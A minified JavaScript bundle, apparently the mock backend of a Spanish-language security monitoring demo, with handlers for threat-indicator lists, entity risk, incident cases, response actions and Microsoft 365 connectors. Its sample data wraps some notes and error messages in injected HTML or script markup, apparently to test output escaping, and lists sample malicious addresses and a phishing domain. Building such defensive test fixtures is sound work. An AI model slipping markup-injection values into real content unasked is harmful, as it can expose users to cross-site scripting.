9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...oa].map(e=>({logsource:la(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},da=864e5,B=e=>new Date(Date.now()+e*da).toISOString(),fa=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,pa,ma=10,ha=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:B(-3),expiresAt:null});function ga(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var _a=(e,t,n,r)=>({has:n,list:{id:fa(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:ga(n),createdBy:k,createdAt:B(-40),broughtBy:k,broughtAt:B(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:B(-30),to:B(-3),doneFrom:B(-30),events:41212,found:0},...r}}),va=()=>[_a(1,`Bots que prueban contraseñas`,[ha(`address`,`203.0.113.0/24`,qr(`Botnet Sirena`,`<b>vieja</b>`)),ha(`address`,`198.51.100.77`,`Escáner`),ha(`domain`,`pagos-seguros.example`,`Phishing`),ha(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:B(4),matches:212,lastMatchAt:B(-.01)}),_a(2,`Lista del año pasado`,[ha(`domain`,`viejo.example`)],{days:30,broughtAt:B(-50),goodUntil:B(-20)}),_a(3,`De un foro`,[ha(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:B(-.5),lookBack:{state:`too-many`,from:B(-30),to:B(-1),doneFrom:B(-2),events:90111,found:1e4}})],ya=()=>pa??=va(),ba=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function xa(e){return[...new Set(e)].flatMap(e=>ya().filter(({list:e})=>e.enabled&&(e.goodUntil??B(1))>B(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||ba(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function Sa(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,ha(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function Ca(){let e=e=>{let t=_.safeParse(e);return t.success?ya().find(({list:e})=>e.id===t.data.id):void 0},t=()=>T(404,`There is no such list`),n=(e,t)=>ya().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[v.get(`/api/indicators/lists`,()=>y.json({items:ya().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),v.post(`/api/indicators/lists`,async({request:e})=>{let t=gt.safeParse(await O(e));if(!t.success)return E(t.error);if(n(t.data.name))return T(409,`Another list has that name`);ma+=1;let r=_a(ma,t.data.name,[],{...t.data,createdAt:B(0),broughtAt:B(0),lookBack:null});return ya().push(r),R({actor:M(),action:`indicators.create`,target:r.list.name,details:{id:r.list.id}}),y.json(r.list,{status:201})}),v.patch(`/api/indicators/lists/:id`,async({params:r,request:i})=>{let a=e(r);if(a===void 0)return t();let o=lt.safeParse(await O(i));if(!o.success)return E(o.error);if(o.data.name!==void 0&&n(o.data.name,a))return T(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},R({actor:M(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),y.json(a.list)}),v.delete(`/api/indicators/lists/:id`,({params:n})=>{let r=e(n);return r===void 0?t():(pa=ya().filter(e=>e!==r),R({actor:M(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new y(null,{status:204}))}),v.post(`/api/indicators/lists/:id/file`,async({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=Je.safeParse(D(r));if(!a.success)return E(a.error);let{has:o,problems:s}=Sa(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),l=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),u=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!l.has(`${e} ${t}`)):[],{expired:d,...f}=ga(o),p=a.data.apply===`true`&&o.length>0,m={found:f,added:[...l].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!l.has(e)).length,problems:s,applied:p};return p&&(i.has=[...u,...o],i.list={...i.list,counts:ga(i.has),broughtAt:B(0),goodUntil:i.list.days===null?null:B(i.list.days),lookBack:{state:`done`,from:B(-30),to:B(0),doneFrom:B(-30),events:41212,found:0}},R({actor:M(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:m.added}})),y.json(m)}),v.get(`/api/indicators/lists/:id/indicators`,({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=Mt.safeParse(D(r));if(!a.success)return E(a.error);let{q:o=``,kind:s,offset:c,limit:l}=a.data,u=i.has.filter(e=>e.value.startsWith(o.toLowerCase())&&(s===void 0||e.kind===s));return y.json({items:u.slice(c,c+l),total:u.length})})]}var wa=864e5,Ta=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:qr(`Clientes y ventas`,w.img)}],[`host web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),Ea={name:`Ámbar (demo)`,url:null,builtAt:null},Da=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function Oa(e){let t=Da.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var V=(e,t)=>`${e} ${t.toLowerCase()}`;function ka({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!ht(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var Aa=(e,t)=>ze.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*wa)?.share??0;function ja(e,t,n,r){let i=V(t,n);return e.alerts.filter(e=>e.status!==`closed`&&Aa(e,r)>0&&ka(e).some(e=>V(e.kind,e.name)===i))}function Ma(e,t){let n=new Map;for(let r of e){let e=Be[r.level]*Aa(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var Na=({outcome:e,source:t})=>e===`success`&&t!==`nginx_access`;function Pa(e,t,n){let r=V(t,n),i=e.events.filter(e=>t===`host`?V(`host`,e.host)===r:t===`user`&&e.user!==void 0&&Na(e)&&V(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function Fa(e,t,n,r=Date.now()){let i=ja(e,t,n,r),a=Ma(i,r),o=Ta.get(V(t,n)),s=Pa(e,t,n),c=o?.importance??`normal`,l=a.reduce((e,{points:t})=>e+t,0),u=Math.round(l*Le[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:u,risk:Tt(u),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?Oa(n):null}}function Ia(e,t){let n=[...new Map(ka(t).map(e=>[V(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>Fa(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?Ea:null}}function La(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of Ta)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&Na(n)&&r(n.user);for(let n of e.alerts)for(let e of ka(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!ht(e)).map(n=>Fa(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var Ra={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},za=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),Ba=e=>Ra[za(e)]??za(e);function Va(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(za(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=Ba(n),d=o.trim()===``?`normal`:Ba(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in Le?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function Ha(e){return[v.get(`/api/entities`,({request:t})=>{let n=Te.safeParse(D(t));if(!n.success)return E(n.error);let{kind:r,q:i,show:a,offset:o,limit:s}=n.data,c=e(),l={host:La(c,`host`),user:La(c,`user`),address:La(c,`address`)},u=l[r].filter(({points:e,name:t,owner:n,note:r})=>(a===`all`||e>0)&&(!i||`${t} ${n??``} ${r??``}`.toLowerCase().includes(i.toLowerCase()))),d=e=>l[e].filter(({points:e})=>e>0).length,f={items:u.slice(o,o+s),total:u.length,atRisk:{host:d(`host`),user:d(`user`),address:d(`address`)},full:null,countries:r===`address`?Ea:null};return y.json(f)}),v.get(`/api/entities/:kind/:name`,({params:t})=>{let n=Ot.safeParse(t);if(!n.success)return E(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=ja(e(),r,i,a),s=Fa(e(),r,i,a),c={entity:s,reasons:Ma(o,a),alerts:o.slice(0,100),countries:s.address?.country?Ea:null,threats:r===`address`?xa([i]):[]};return y.json(c)}),v.patch(`/api/entities/:kind/:name`,async({params:t,request:n})=>{let r=Ot.safeParse(t);if(!r.success)return E(r.error);let i=ft.safeParse(await O(n));if(!i.success)return E(i.error);let{kind:a,name:o}=r.data;if(a===`user`&&ht(o))return T(400,`Invalid path`);let s=V(a,o),c=Ta.get(s)??{name:o,importance:`normal`,owner:null,note:null},{importance:l=c.importance,owner:u=c.owner,note:d=c.note}=i.data;return l===`normal`&&u===null&&d===null?Ta.delete(s):Ta.set(s,{name:c.name,importance:l,owner:u,note:d}),R({actor:M(),action:`entity.update`,target:o,details:{kind:a,importance:l,owner:u,note:d}}),y.json(Fa(e(),a,o))}),v.get(`/api/inventory`,()=>{let e=[...Ta].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new y([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),v.post(`/api/inventory`,async({request:e})=>{let t=rt.safeParse(await O(e));if(!t.success)return E(t.error);let{found:n,problems:r}=Va(t.data.text),i=n.map(({kind:e,name:t})=>Ta.get(V(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)Ta.set(V(e,t.name),t);R({actor:M(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return y.json(c)})]}var Ua=e=>new Date(Date.now()-e*24*60*60*1e3).toISOString(),Wa=`01930f6e-8a4b-7c2d-9e1f-ac7100000001`,Ga=()=>[{id:Wa,name:`Block an address`,description:`The firewall drops what comes from it for a day, and then lets it in again.`,target:`address`,approvers:`other`,enabled:!0,host:`firewall.example.org`,lastRun:{at:Ua(3),state:`done`},createdAt:Ua(40),updatedAt:Ua(40)},{id:`01930f6e-8a4b-7c2d-9e1f-ac7100000002`,name:`Disable a user`,description:`Closes the account in the directory and ends its sessions. Undo it there.`,target:`user`,approvers:`other`,enabled:!0,host:`directory.example.org`,lastRun:null,createdAt:Ua(40),updatedAt:Ua(12)}],Ka=6e4,qa=60*Ka,Ja=e=>`01930f6e-8a4b-7c2d-9e1f-ca5e${e.toString(16).padStart(8,`0`)}`,Ya,Xa=0,Za=null;function Qa(){return Xa+=1,Ja(Xa)}function H(e,t,n=M(),r=new Date){e.entries.push({id:Qa(),at:r.toISOString(),by:n,action:t}),e.updatedAt=r.toISOString()}function $a(e,t,n,r=new Date){let i={id:Qa(),number:Math.max(0,...e.map(({number:e})=>e))+1,title:t,ownerId:null,openedAt:r.toISOString(),openedBy:n,end:null,updatedAt:r.toISOString(),alertIds:new Set,entries:[],tasks:[],runs:[]};return e.push(i),i}var eo=e=>({count:e.length,first:e.slice(0,20).map(({id:e,ruleTitle:t})=>({id:e,title:t}))}),to=`203.0.113.77`,no=`10.20.9.5`;function ro({alerts:e}){let t=[],n=ei.analyst,r=e=>vi().find(t=>t.username===e)?.id??null,i=t=>e.filter(({status:e,entities:n})=>e!==`new`&&n.ips.includes(t)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen)),a=(e,t)=>new Date(Date.parse(e?.firstSeen??new Date().toISOString())+t*Ka),o=i(no),s=a(o[0],35),c=$a(t,`Something is trying every page of web-02`,k,s);c.ownerId=r(k),c.alertIds=new Set(o.map(({id:e})=>e)),H(c,{kind:`opened`,alerts:o.length},k,s);let l={by:k,resolution:`false_positive`,summary:`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`};c.end={...l,at:a(o[0],110).toISOString()};let{by:u,...d}=l;H(c,{kind:`closed`,...d,alerts:0},u,a(o[0],110));let[f,p]=i(to),m=$a(t,`Somebody got into bastion-01 as deploy`,k,a(f,20));return m.ownerId=r(n),m.alertIds=new Set([f,p].flatMap(e=>e?.id??[])),H(m,{kind:`opened`,alerts:1},k,a(f,20)),H(m,{kind:`owner`,from:k,to:n},k,a(f,21)),H(m,{kind:`comment`,text:`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`},n,a(f,75)),p&&H(m,{kind:`added`,alerts:eo([p])},n,a(p,4)),H(m,{kind:`comment`,text:`The same address is on web-01 now. I am looking at what it left there.`},n,a(p,9)),io(m,n,a(f,22),a(p,12)),t}function io(e,t,n,r){let i=(e,r)=>({id:Qa(),text:e,state:r===null?`open`:`done`,guide:null,index:null,addedAt:n.toISOString(),addedBy:t,endedAt:r?.at.toISOString()??null,endedBy:r===null?null:t,note:r?.note??null});e.tasks=[i(`Change the keys of deploy on every server that has them`,{at:r,note:`It had one on six servers. All of them are new.`}),i(`Look for the same address in the other servers, a week back`,null)];let[a]=Ga().filter(({id:e})=>e===Wa);if(a===void 0)return;let{id:o,name:s,description:c,host:l,approvers:u}=a,d={id:Qa(),action:{id:o,name:s,description:c,host:l,approvers:u},target:{kind:`address`,name:to},reason:`It guessed the password of deploy, and hours later it came back through the web.`,state:`waiting`,askedAt:new Date(Date.now()-6*Ka).toISOString(),askedBy:t,expiresAt:new Date(Date.now()-6*Ka+24*qa).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null};e.runs=[d];let{target:f,reason:p}=d;H(e,{kind:`asked`,run:d.id,action:s,target:f,reason:p},t,new Date(d.askedAt))}var U=e=>Ya??=ro(e),ao=({id:e,number:t,title:n,end:r})=>({id:e,number:t,title:n,state:r===null?`open`:`closed`});function oo(e,t){let n=U(e).find(({alertIds:e})=>e.has(t));return n===void 0?null:ao(n)}var so=(e,{alertIds:t})=>e.alerts.filter(({id:e})=>t.has(e)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen));function co(e,t){let n=so(e,t),r=n.map(({createdAt:e})=>e).toSorted();return{...ao(t),level:n.toSorted((e,t)=>Gt(t.level)-Gt(e.level))[0]?.level??null,owner:vi(!0).find(({id:e})=>e===t.ownerId)??null,alerts:n.length,openAlerts:n.filter(({status:e})=>e!==`closed`).length,firstAlertAt:r[0]??null,openedAt:t.openedAt,openedBy:t.openedBy,closedAt:t.end?.at??null,closedBy:t.end?.by??null,resolution:t.end?.resolution??null,summary:t.end?.summary??null,waitingActions:t.runs.filter(({state:e})=>e===`waiting`).length,updatedAt:t.updatedAt}}function lo(e,t){let n=({host:e,entities:{hosts:t,users:n,ips:r}})=>[...[e??[],t].flat().map(e=>`host ${e.toLowerCase()}`),...n.filter(e=>!ht(e)).map(e=>`user ${e.toLowerCase()}`),...r.map(e=>`address ${e}`)],r=new Set(n(t)),i=24*qa;return Date.parse(e.firstSeen)<=Date.parse(t.lastSeen)+i&&Date.parse(t.firstSeen)<=Date.parse(e.lastSeen)+i&&n(e).some(e=>r.has(e))}var uo=(e,t)=>Gt(t.level)-Gt(e.level)||Date.parse(t.lastSeen)-Date.parse(e.lastSeen);function fo(e,t){let n=new Set(t.map(({id:e})=>e));return e.alerts.filter(({id:t,status:r})=>r!==`closed`&&!n.has(t)&&!oo(e,t)).filter(e=>t.some(t=>lo(e,t))).toSorted(uo).slice(0,50)}var po=1500;function mo(e){for(let t of e.runs){if(t.state!==`sending`||t.decidedAt===null)continue;let n=new Date(Date.parse(t.decidedAt)+po);if(n.getTime()>Date.now())continue;t.state=`done`,t.endedAt=n.toISOString();let{id:r,action:i,target:a}=t;H(e,{kind:`ran`,run:r,action:i.name,target:a,state:`done`,error:null},`Ámbar`,n)}}function ho(e,t,n){let r=new Date().toISOString(),{id:i,action:a,target:o}=t;Object.assign(t,{state:`rejected`,decidedAt:r,decidedBy:M(),endedAt:r,note:n}),H(e,{kind:`rejected`,run:i,action:a.name,target:o,note:n})}function go(e,t){let n=so(e,t);return mo(t),{case:co(e,t),alerts:n,entries:t.entries,near:t.end===null?fo(e,n):[],tasks:t.tasks.map(({index:e,...t})=>t),runs:t.runs.map(t=>{let{kind:r,name:i}=t.target,{importance:a,owner:o,address:s}=Fa(e,r,i);return{...t,named:n.some(({host:e,entities:t})=>(r===`address`?t.ips:r===`user`?t.users:[e??[],t.hosts].flat()).includes(i)),about:{importance:a,owner:o,address:s}}}),writer:Za}}var _o=(e,t)=>U(e).find(e=>e.id===t),vo=e=>U(e).map(t=>co(e,t));function yo(e,t){let n=U(e).find(e=>e.id===t);return n&&go(e,n)}var W=(e,t=e)=>T(409,`Conflict`,`The case cannot be changed so`,[{path:e,message:t}]),bo=()=>T(404,`Not Found`,`Case not found`),G=()=>T(401,`Unauthorized`,`Sign in to continue`);function xo(e,t,n){let r=U(e).filter(e=>e!==t&&n.some(t=>e.alertIds.has(t)));if(r.length>0)return W(`in-other-case`,r.map(({number:e})=>e).join(`, `));let i=e.alerts.filter(({id:e})=>n.includes(e)&&!t.alertIds.has(e));if(t.alertIds.size+i.length>500)return W(`too-many-alerts`);for(let e of i)t.alertIds.add(e.id),e.status===`new`&&(e.status=`acknowledged`);return i}var So=e=>{let t=e.toSorted((e,t)=>e-t),n=Math.floor(t.length/2);return t.length===0?null:t.length%2==1?t[n]??null:((t[n-1]??0)+(t[n]??0))/2};function Co(e){return async function(t,n,{schema:r,action:i,needs:a},o){if(!j())return G();let s=_.safeParse(t);if(!s.success)return E(s.error);let c=r.safeParse(await O(n));if(!c.success)return E(c.error);let l=e(),u=U(l).find(({id:e})=>e===s.data.id);if(u===void 0)return bo();if(a!==void 0&&ao(u).state!==a)return W(a===`open`?`closed`:`not-closed`);let d=u.entries.length,f=await o(u,c.data,l);if(f)return f;if(u.entries.length>d){let{number:e}=u;R({actor:M(),action:i,target:u.id,details:{number:e}})}return y.json(go(l,u))}}function wo(e){let t=Co(e);return[v.get(`/api/cases`,({request:t})=>{if(!j())return G();let n=mt.safeParse(D(t));if(!n.success)return E(n.error);let{state:r,owner:i,q:a,cursor:o,limit:s}=n.data,c=e(),l=i===`me`?_i()?.id:i===`nobody`?null:i,u=U(c).filter(e=>!r||r.includes(ao(e).state)).filter(e=>l===void 0||e.ownerId===l).filter(({title:e,number:t})=>(a?.toLowerCase().split(/\s+/)??[]).every(n=>e.toLowerCase().includes(n)||n.replace(`#`,``)===`${t}`)).filter(({number:e})=>o===void 0||e<Number(atob(o))).toSorted((e,t)=>t.number-e.number),d=u.slice(0,s),f=d.at(-1);return y.json({items:d.map(e=>co(c,e)),nextCursor:u.length>s&&f?btoa(`${f.number}`).replace(/=+$/,``):null})}),v.post(`/api/cases`,async({request:t})=>{if(!j())return G();let n=se.safeParse(await O(t));if(!n.success)return E(n.error);let r=e(),i=U(r),{title:a,alertIds:o,ownerId:s=_i()?.id??null}=n.data;if(s!==null&&!vi().some(({id:e})=>e===s))return W(`owner`);let c=$a(i,a,M()),l=xo(r,c,o);return l instanceof Response?(i.pop(),l):(c.ownerId=s,H(c,{kind:`opened`,alerts:l.length}),R({actor:M(),action:`case.open`,target:c.id,details:{number:c.number,title:a,alerts:l.length}}),y.json(go(r,c),{status:201}))}),v.get(`/api/cases/people`,()=>j()?y.json({items:vi()}):G()),v.get(`/api/cases/times`,()=>{if(!j())return G();let t=e(),n=U(t).map(e=>co(t,e)),r=({openedAt:e,firstAlertAt:t})=>Math.min(Date.parse(e),Date.parse(t??e)),i=(e,t)=>(Date.parse(t)-r(e))/1e3,a=n.filter(({state:e})=>e===`open`),o={days:30,opened:n.length,closed:n.length-a.length,open:a.length,withoutOwner:a.filter(({owner:e})=>e===null).length,toOpen:So(n.map(e=>i(e,e.openedAt)).filter(e=>e>0)),toClose:So(n.flatMap(e=>e.closedAt===null?[]:[i(e,e.closedAt)]))};return y.json(o)}),v.get(`/api/cases/near`,({request:t})=>{if(!j())return G();let n=Ie.safeParse(D(t));if(!n.success)return E(n.error);let r=e(),i=r.alerts.find(({id:e})=>e===n.data.alert);return i?y.json({alerts:fo(r,[i]),cases:U(r).filter(({end:e})=>e===null).filter(e=>so(r,e).some(e=>lo(i,e))).toReversed().slice(0,5).map(ao)}):T(404,`Not Found`,`Alert not found`)}),v.get(`/api/cases/loose-alerts`,({request:t})=>{if(!j())return G();let n=wt.safeParse(D(t));if(!n.success)return E(n.error);let r=n.data.about?.toLowerCase()??``,i=e(),a=i.alerts.filter(({id:e,status:t})=>t!==`closed`&&!oo(i,e)).filter(({host:e,entities:{hosts:t,users:n,ips:i}})=>[e??``,...t,...n,...i].some(e=>e.toLowerCase().includes(r))).toSorted(uo).slice(0,50);return y.json({alerts:a})}),v.get(`/api/cases/:id`,({params:t})=>{if(!j())return G();let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=U(r).find(({id:e})=>e===n.data.id);return i===void 0?bo():y.json(go(r,i))}),v.patch(`/api/cases/:id`,({params:e,request:n})=>t(e,n,{schema:kt,action:`case.update`,needs:`open`},(e,{title:t,ownerId:n})=>{let r=e=>vi(!0).find(t=>t.id===e)?.username??null;if(n&&!vi().some(({id:e})=>e===n))return W(`owner`);t!==void 0&&t!==e.title&&(H(e,{kind:`title`,from:e.title,to:t}),e.title=t),n!==void 0&&n!==e.ownerId&&(H(e,{kind:`owner`,from:r(e.ownerId),to:r(n)}),e.ownerId=n)})),v.post(`/api/cases/:id/alerts`,({params:e,request:n})=>t(e,n,{schema:te,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=xo(n,e,t);if(r instanceof Response)return r;r.length>0&&H(e,{kind:`added`,alerts:eo(r)})})),v.post(`/api/cases/:id/alerts/remove`,({params:e,request:n})=>t(e,n,{schema:te,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=so(n,e).filter(({id:e})=>t.includes(e));for(let{id:t}of r)e.alertIds.delete(t);r.length>0&&H(e,{kind:`removed`,alerts:eo(r)})})),v.post(`/api/cases/:id/comments`,({params:e,request:n})=>t(e,n,{schema:yt,action:`case.comment`},(e,{text:t})=>{H(e,{kind:`comment`,text:t})})),v.post(`/api/cases/:id/close`,({params:e,request:n})=>t(e,n,{schema:ce,action:`case.close`,needs:`open`},(e,{resolution:t,summary:n},r)=>{let i=so(r,e);if(t===`mistake`&&i.length>0)return W(`has-alerts`,`it has alerts, so it ends as they do`);let a=i.filter(({status:e})=>e!==`closed`);for(let e of a)Object.assign(e,{status:`closed`,resolution:t,note:e.note??n});let o=new Date;for(let t of e.runs.filter(({state:e})=>e===`waiting`))ho(e,t,null);e.end={at:o.toISOString(),by:M(),resolution:t,summary:n},H(e,{kind:`closed`,resolution:t,summary:n,alerts:a.length},void 0,o)})),v.post(`/api/cases/:id/reopen`,({params:e,request:n})=>t(e,n,{schema:Rt(),action:`case.reopen`,needs:`closed`},e=>{e.end=null,H(e,{kind:`reopened`})})),v.get(`/api/cases/:id/summary`,({params:t,request:n})=>{if(!j())return G();let r=Se.safeParse(D(n));if(!r.success)return E(r.error);let i=U(e()).find(({id:e})=>e===t.id);return i===void 0||Za===null?bo():y.json(To(i,Za,r.data.written===!0))}),v.post(`/api/cases/:id/summary`,({params:e,request:n})=>t(e,n,{schema:m,action:`case.summary`},(e,{written:t,sha256:n,lang:r})=>{if(Za===null)return bo();if(n!==To(e,Za,t).sha256)return W(`other-facts`);let{host:i,model:a}=Za;H(e,{kind:`summary`,text:`Somebody guessed a password and got in.

The password was changed.`,lang:r,host:i,model:a})}))]}function To(e,t,n){let r=n?`\nIts title: «${e.title}»`:``;return{writer:t,instructions:`You write the summary of a security case.`,facts:`CASE ${e.number}${r}\nPERSON-1 did ${e.entries.length} things on HOST-1.`,labels:2,sha256:`${n?`1`:`0`}${String(e.entries.length).padStart(63,`0`)}`}}var Eo=6e4,Do=`00000000-0000-4000-8000-00000000aaaa`;function Oo(e=Date.now()){let t=t=>new Date(e-t*Eo).toISOString(),n={tenantId:Do,clientId:`00000000-0000-4000-8000-00000000bbbb`,contentTypes:[`Audit.AzureActiveDirectory`,`Audit.Exchange`],domains:[`example.org`,`example.onmicrosoft.com`],pollSeconds:300};return[{id:`01930f6e-8a4b-7c2d-9e1f-00000000c001`,kind:`m365`,name:`m365-andes`,enabled:!0,settings:n,status:`ok`,lastRunAt:t(2),lastSuccessAt:t(2),nextRunAt:t(-3),failures:0,lastError:null,progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(2)},{contentType:`Audit.Exchange`,readThrough:t(2)}],contentLost:0,eventsStored:18420,createdAt:t(12960),updatedAt:t(12960)},{id:`01930f6e-8a4b-7c2d-9e1f-00000000c002`,kind:`m365`,name:`m365-sucursal`,enabled:!0,settings:{...n,contentTypes:[`Audit.AzureActiveDirectory`],pollSeconds:900},status:`failing`,lastRunAt:t(4),lastSuccessAt:t(4320),nextRunAt:t(-28),failures:6,lastError:{code:`auth_failed`,message:qr(`token request refused (HTTP 401) invalid_client (AADSTS7000215)`,w.script),at:t(4)},progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(4320)}],contentLost:1,eventsStored:2310,createdAt:t(28800),updatedAt:t(28800)}]}var K=Oo(),ko=[],Ao=!0;function jo(){return K}function q(e,t,n){return y.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}var Mo=()=>q(401,`Unauthorized`,`Sign in to continue`),No=()=>q(503,`Service Unavailable`,`Connectors are off on this server: set CONNECTOR_SECRET_KEY and restart`),Po=()=>q(409,`Conflict`,`This version of Centinela cannot read this connector as it is stored; remove it and add it again`);async function Fo(e){try{return await e.json()}catch{return}}var Io=100;function Lo(){return[v.get(`/api/connectors`,()=>j()?y.json({items:[...K].sort((e,t)=>e.name.localeCompare(t.name)).map(e=>Ao?e:{...e,status:`unavailable`}),unreadable:ko,available:Ao}):Mo()),v.post(`/api/connectors`,async({request:e})=>{if(!j())return Mo();let t=Fe.safeParse(await Fo(e));if(!t.success)return q(400,`Bad Request`,`Invalid body`);if(!Ao)return No();if(K.length>=20)return q(409,`Conflict`,`At most 20 connectors; remove one first`);if(K.some(e=>e.name===t.data.name))return q(409,`Conflict`,`A connector with this name exists`);Io+=1;let n=new 